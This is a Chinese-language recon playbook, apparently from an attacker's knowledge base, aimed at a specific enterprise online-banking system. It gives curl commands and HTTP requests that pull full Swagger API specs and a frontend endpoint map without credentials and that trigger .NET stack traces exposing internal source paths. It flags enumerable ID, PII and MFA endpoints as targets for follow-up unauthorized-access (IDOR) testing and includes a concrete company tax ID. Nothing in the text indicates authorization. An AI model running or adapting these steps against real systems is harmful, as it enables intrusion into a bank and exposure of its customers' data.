# OBE 企业网银：Swagger 全量 API 地图 + 前端 settings.json 端点表 + .NET 异常栈源码路径，全部匿名可读

> 关联：同 host、同 ECHEQ 模块的**未授权数据面**（cliente/disponible/controlRiesgo 按任意 CUIT 取值）见 kb:obe-bandeja-cheques-echeq-bff-no-auth-unauth-write-mfa-stack（id 1066）。本条是它的**上游侦察面**：先把接口清单和端点表白嫖出来，再去逐个验证鉴权。settings.json 通用手法另见 kb:spa-env-settings-json-unauth-apikey-leak（id 510）。

## 1. 目标形态与前置

- 企业网银 SPA，路径前缀 `/obe/`；每个业务模块一个独立 .NET BFF：
  - API：`/obe/modulos/<modulo>/api/v1.0/`、`/api/v2.0/`
  - 静态资源：`/obe/modulos/<modulo>/assets/`
- 已知模块（本目标）：`bff-obe-acuerdo-cuenta-corriente`（协议/应收账款）、`financiacion/bandeja-cheques-echeq`（电子支票贴现）、`precios`。
- **零账号、零 Cookie、零 Authorization**；HTTPS 443 可达即可。
- 本机挂系统代理 / fake-ip 时：`curl --noproxy '*'` 或 `requests.Session().trust_env=False`，否则代理页会造出假 200 / 假 JSON。
- 限速 ≥3s/请求，全程只读 GET。

## 2. 步骤一：定位 Swagger 规范的真实路径

直接猜 `.NET` 默认的 `/swagger/v1/swagger.json` 通常 404。正确做法是先拿模块根目录的 UI 入口和它的 `index.js`：

```bash
H=https://<HOST>
M=/obe/modulos/bff-obe-acuerdo-cuenta-corriente

# UI 入口：301 -> index.html -> 200 Swagger UI
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H$M/"

# 关键：index.js 里的 configObject 定义规范文件地址
curl -sS --noproxy '*' "$H$M/index.js" | head -c 2000
# 期望看到 urls: [{url: ".../v1/swagger.json", name: "v1"}, {url: ".../v2/swagger.json", name: "v2"}]
```

判据：`index.js` 返回 JS 且含 `swagger.json` 字面量；UI 页 200。

## 3. 步骤二：拉全量规范 —— 直接得到越权面清单

```bash
curl -sS --noproxy '*' "$H$M/v1/swagger.json" -o v1.json   # 实测 200 / 33665B
curl -sS --noproxy '*' "$H$M/v2/swagger.json" -o v2.json   # 实测 200 / 5049B
```

实测内容：

- `info.title` = `Spv.BFF.ObeAcuerdosCuentaCorriente`（后端程序集/命名空间泄露）
- `paths` 共 **26** 条，例如：

```text
GetListadoCuentasVista
GetListadoAcuerdosxPersona
GetComprobante/{IdTransaccion}          <- 可枚举 ID 参数
GetComprobantexIdAsiento/{IdAsiento}    <- 可枚举 ID 参数
GetCorreoElectronicoCliente             <- PII 面
GetSumaMontoTotalAcuerdos
ObtenerEjecutivoAsignado
EnviarNotificacionViaEmail              <- 动作面
EnviarSoftToken                         <- MFA 动作面
ValidarSoftToken                        <- MFA 动作面
```

- v2 规范只有一条：`POST AltaAcuerdoMultipleFirmante`（写端点）。

要点：
1. 规范文件本身就是**后续测试清单**：对每个 path 用空 body / 演示参数各打一次，看是 401/403 还是业务 JSON 回显。
2. v2 往往只收录写接口，不要以为 v1 就是全部；两个都拉。
3. 带 `{Id}` 的 path 直接给出可枚举参数名，是 IDOR 测试的现成输入。

## 4. 步骤三：前端 settings.json 暴露 BFF 基址与 30 条端点表

```bash
curl -sS --noproxy '*' "$H/obe/modulos/bandeja-cheques-echeq/assets/settings.json"
# 200 / 1764B
```

结构（KEY 即端点相对路径，值为路径字符串）：

```json
{
  "bffBaseUrl": "https://<HOST>/obe/modulos/financiacion/bandeja-cheques-echeq/api/",
  "cliente": "v1.0/cliente",
  "limiteDisponible": "v1.0/disponible",
  "documentos": "...", "operation": "...", "controlRiesgo": "...",
  "controlRiesgoSinRecurso": "...", "permisos": "...",
  "Consultar": "...", "Descargar": "...", "Aceptar": "...", "Verificar": "...",
  "datosUsuario": "...", "cda": "v1.0/cda/generar/{cuitEmpresa}", "validar": "...",
  "parametria": "...", "userSession": "...",
  "firebase": { "apiKey": "<REDACTED>", "projectId": "<REDACTED>" }
}
```

- 约 30 条路径，直接拼 `bffBaseUrl + value` 就是完整 URL 清单，省掉目录爆破。
- Firebase `apiKey` / `projectId` 在纯前端配置里明文派发（web key 本身不是密文，但配合未加 App Check 的 Remote Config 可横向拉生产配置，验证时只发 1–2 次只读请求）。

## 5. 步骤四：异常栈回吐 .NET 命名空间与内部源码路径

对一个依赖下游资源/参数的 GET 发请求，让后端抛未捕获异常：

```http
GET /obe/modulos/financiacion/bandeja-cheques-echeq/api/v1.0/cda/generar/33517471459 HTTP/1.1
Host: <HOST>
Accept: application/json

HTTP/1.1 400
{
  "source": "BFF.Obe.Bandeja.ChequeEcheq.Infraestructure",
  "stackTrace": "   at BFF.Obe.Bandeja.ChequeEcheq.Infraestructure.Repositories.Documentos.Cda.CdaRepository.GenerateCda(...) in /src/Infrastructure/BFF.Obe.Bandeja.ChequeEcheq.Infrastructure.DataBase/Repositories/Documentos/Cda/CdaRepository.cs:line 69"
}
```

```http
GET /obe/modulos/financiacion/bandeja-cheques-echeq/api/v1.0/precios/preciosYContratos HTTP/1.1
Host: <HOST>

HTTP/1.1 500
... in /src/Core/API.factoring.Aplication/Features/Precio/PrecioYContratoRequest.cs:line 39
```

可提取：
- 完整命名空间/程序集名（`BFF.Obe.Bandeja.ChequeEcheq.Infraestructure`）→ 版本与内部架构推断；
- 解决方案目录结构（`/src/Infrastructure/...`、`/src/Core/...`）→ 代码搜索/供应链推断；
- 精确文件名 + 行号 → 定位具体业务分支与参数校验点。

## 6. 判据

满足任一即可判定该信息泄露成立：

1. `<module>/v1/swagger.json` 或 `/v2/swagger.json` 无凭据返回 200 且 JSON 含 `paths`；
2. `<module>/assets/settings.json` 无凭据 200 且其 KEY/VALUE 形态为端点映射（含 `bffBaseUrl`）；
3. 任意错误响应正文含 `.cs:line N`、`/src/` 前缀或 `BFF.*` / `Spv.*` 命名空间；
4. 对照：同 host 的 `/obe/api/*` 在无 token 时返回 401 —— 说明上述放行是模块 BFF 的问题，而非网关整体放开。

## 7. 常见失败原因

| 现象 | 原因 |
|---|---|
| 拿到 200 但正文是 HTML 代理页 | 走了系统代理，未加 `--noproxy '*'` / `trust_env=False` |
| `/swagger/v1/swagger.json` 404 | 该模块用 Swashbuckle 自定义路由，规范在 `/v1/swagger.json`，需从 `index.js` 的 configObject 取 |
| 只看到 Swagger UI 页就收手 | 没去拉规范文件，等于没拿到接口清单 |
| 以为 v1 就是全部 | v2 常只收录写接口（本例 `AltaAcuerdoMultipleFirmante`） |
| cda/generar 400 就判定失败 | 400 是下游 ServiceUnavailable，**异常栈本身就是泄露证据**，不是 WAF 拦截 |
| 报错里只有泛化消息 | 后端开了自定义异常处理/生产模式，本条在此目标上不成立 |

## 8. 复测降级条件

若 `v1/v2/swagger.json` 或 `assets/settings.json` 在无 Cookie 时返回 401/404，或错误响应被替换为不含真实源码路径/命名空间的通用错误体，则本条降级。